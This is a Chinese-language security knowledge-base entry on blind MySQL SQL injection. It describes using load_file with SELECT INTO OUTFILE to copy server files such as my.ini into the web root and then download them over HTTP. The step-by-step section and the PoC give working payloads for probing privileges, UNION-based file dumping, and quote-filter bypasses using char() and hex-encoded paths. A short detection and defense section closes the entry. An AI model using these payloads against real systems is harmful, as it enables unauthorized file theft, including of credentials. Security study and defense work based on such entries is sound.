---
id: web-generic-sqli-mysql-load-file-into-outfile-web-dir-exfil
title: 无回显时的文件外带：SELECT load_file(源文件) INTO OUTFILE(Web 可写目录) 把服务器文件转存到 Web 目录后 HTTP 下载
type: scenario
domain: web
path: web/generic/sqli
technique: mysql-load-file-into-outfile-web-dir-exfiltration
tags:
- web
- sqli
- mysql
- load-file
- outfile
- file-read
- exfiltration
- file-write
- waf-bypass
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1539
  verified_at: '2026-12-22T17:00:51+08:00'
  notes: 已对照原文 Background-3 段落核对：load_file 使用条件（权限/文件在服务器上/完整路径/小于 max_allowed_packet）、and (select count(*) from mysql.user)>0/* 权限探测、TIPS 的 select load_file(...) into outfile 转存 Web 目录后 HTTP 下载、char()/hex/反斜杠路径等价写法均与原文一致；路径已示意化，未写入平台或目录名。dedup 复核：related 候选为有回显 UNION 读文件、报错读文件、写 webshell、general_log 等不同链，均未覆盖无回显转存外带组合，new 判定成立。原文未标注 MySQL 版本，不设 affected_versions。未在目标环境复跑。
url: /docs/web/generic/sqli/web-generic-sqli-mysql-load-file-into-outfile-web-dir-exfil/
draft: false
kb_aliases:
- load_file into outfile 转存
- load_file 读文件到 web 目录
- SQL 注入文件外带
- SELECT load_file INTO OUTFILE
- 无回显 load_file 下载
- MySQL 文件转存 web 目录
- mysql.user 权限探测
---

## 一句话结论

当 SQL 注入点没有回显（页面不返回查询结果、或 UNION/报错注入被限制、前台无法导出数据）但数据库账号有 FILE 权限时，可用 `SELECT load_file('<服务器文件绝对路径>') INTO OUTFILE '<Web 可写目录下的新文件>'`：load_file 以数据库进程权限读源文件，INTO OUTFILE 把读到的内容写到 Web 服务器可访问目录，随后直接 HTTP 请求该文件即可下载内容（如 MySQL 的 my.ini、配置文件、系统文件），在无回显条件下完成任意文件读取外带。

## 原理

- MySQL 的 `load_file(file_name)` 以数据库进程权限读取服务器上的文件并作为字符串返回；`SELECT ... INTO OUTFILE 'file_name'` 把查询结果行写到数据库服务器主机上的文件（需 FILE 权限，目标文件不能已存在）。
- 注入点常常没有回显位：页面不回显查询结果、报错被关、或 UNION/报错注入被过滤。此时把 load_file 的结果直接作为 SELECT 的列没有意义——数据出不来。
- 组合：`SELECT load_file('源文件') INTO OUTFILE 'Web 目录/目标文件'` —— load_file 的结果（源文件内容）被 INTO OUTFILE 写到 Web 根目录下的新文件；攻击者再 HTTP 访问该文件下载完整内容，绕过「无回显」。
- 前提是拿到源文件与 Web 目录的绝对路径（原文：PHP 程序 display_errors=on 时报错可泄露 WEB 目录绝对路径；常用路径可积累），且数据库账号具有 FILE 权限（原文用 `and (select count(*) from mysql.user)>0/*` 探测：返回正常说明账号有较高权限，返回错误说明管理员已给数据库账号降权）。
- 原文给出 load_file 的读取条件：必须有权限读取且文件完全可读、文件必须在服务器上、必须指定完整路径、文件必须小于 max_allowed_packet；Windows 下 NTFS 权限受限的文件（如仅 administrators 可读）读不出来。
- 原文示例：`select load_file('<MySQL 目录>\\my.ini') into outfile '<Web 根目录>\\test.php'`，把 my.ini（含 password 项，默认被注释）等配置文件转存到 Web 目录后下载。

## 触发条件

- MySQL 注入点（能执行子查询/语句的注入；UNION、布尔盲注、堆叠查询均可配合）；
- 数据库账号具有 FILE 权限（可用 `and (select count(*) from mysql.user)>0/*` 做前置探测）；
- 知道源文件的绝对路径与 Web 可写目录的绝对路径；
- 源文件可被 MySQL 进程读取、大小小于 max_allowed_packet；
- 目标 OUTFILE 文件不存在（INTO OUTFILE 不能覆盖已存在文件）。

## 利用步骤

1. 探测权限：在注入点追加 `and (select count(*) from mysql.user)>0/*`（注释掉原查询剩余部分），返回正常说明账号权限较高、可尝试 load_file/outfile；返回错误则大概率已被降权。
2. 获取路径：用报错（display_errors=on）或已知默认路径拿到 Web 目录与要读文件的绝对路径。
3. 转存：`... UNION SELECT 1,2,load_file('C:\\...\\my.ini') INTO OUTFILE 'C:\\...\\www\\test.php'` 之类（列数按目标调整），把源文件内容写入 Web 目录下的新文件；或用堆叠/子查询执行 `select load_file('...') into outfile '...'`。
4. 下载：HTTP 请求 `http://target/test.php` 获取源文件内容（如 my.ini 中的 password 项），完成无回显条件下的文件外带。
5. 按需清理该文件（原文未提）。

## PoC

权限探测（原文用法）：

```sql
and (select count(*) from mysql.user)>0/*
```

无回显时把服务器文件转存到 Web 目录（原文 TIPS，路径为示意）：

```sql
select load_file('C:\\...\\mysql\\my.ini') into outfile 'C:\\...\\www\\test.php';
```

注入点中的形态（示意）：

```sql
-1' union select 1,2,load_file('C:\\...\\my.ini') into outfile 'C:\\...\\www\\test.php'--+
```

随后访问 `http://target/test.php` 下载。

原文给出的 load_file 路径等价写法（引号被过滤时可用）：

```sql
load_file(char(99,58,47,98,111,111,116,46,105,110,105))   -- c:/boot.ini 的 ASCII 写法
load_file(0x633a2f626f6f742e696e69)                        -- c:/boot.ini 的十六进制写法
load_file(c:\\boot.ini)                                    -- 路径里 / 用 \\ 代替
```

## 变体与关联

- 关联：[[web-generic-sqli-mysql-union-load-file-read]]（有回显位时 UNION 直接回显 load_file 内容）、[[web-generic-sqli-error-based-load-file-read-hex-chunked]]（报错回显 + hex 分块读文件）、[[web-generic-sqli-mysql-load-file-no-select-if-blind]]（select 被过滤时的盲注读文件）、[[web-generic-sqli-error-based-into-outfile-phpstudy-webshell]]（INTO OUTFILE 写 webshell）、[[web-generic-sqli-mysql-outfile-lines-terminated-single-field-limit]]（LINES TERMINATED BY 控制写入内容）、[[web-generic-sqli-mysql-load-data-infile-file-read]]（LOAD DATA INFILE 导入文件读数据）。
- 变体：`INTO OUTFILE ... LINES TERMINATED BY 0x...` 可控制写入内容；源文件可为 my.ini、数据库/应用配置文件、/etc/passwd、boot.ini 等；也可用 `INTO DUMPFILE` 写单行内容；路径可用 char()/0x 十六进制绕过引号过滤。
- 边界：`secure_file_priv` 限制读写目录、账号无 FILE 权限、源文件不可读或超过 max_allowed_packet、目标文件已存在、Web 目录不可写时失效；原文未标注 MySQL 版本。

## 检测与防御

- 检测：数据库审计中出现 `load_file`/`INTO OUTFILE` 调用；Web 目录出现非业务写入的新文件（尤其 .php/.txt/.ini 等）并被 HTTP 访问；注入日志中出现 `mysql.user` 的 `count(*)` 探测。
- 防御：应用数据库账号最小权限（不给 FILE 权限）、设置 `secure_file_priv` 限制导入导出目录、关闭 display_errors、Web 目录对数据库进程不可写、修复 SQL 注入；WAF 拦截 load_file/into outfile 关键字（注意编码绕过）。
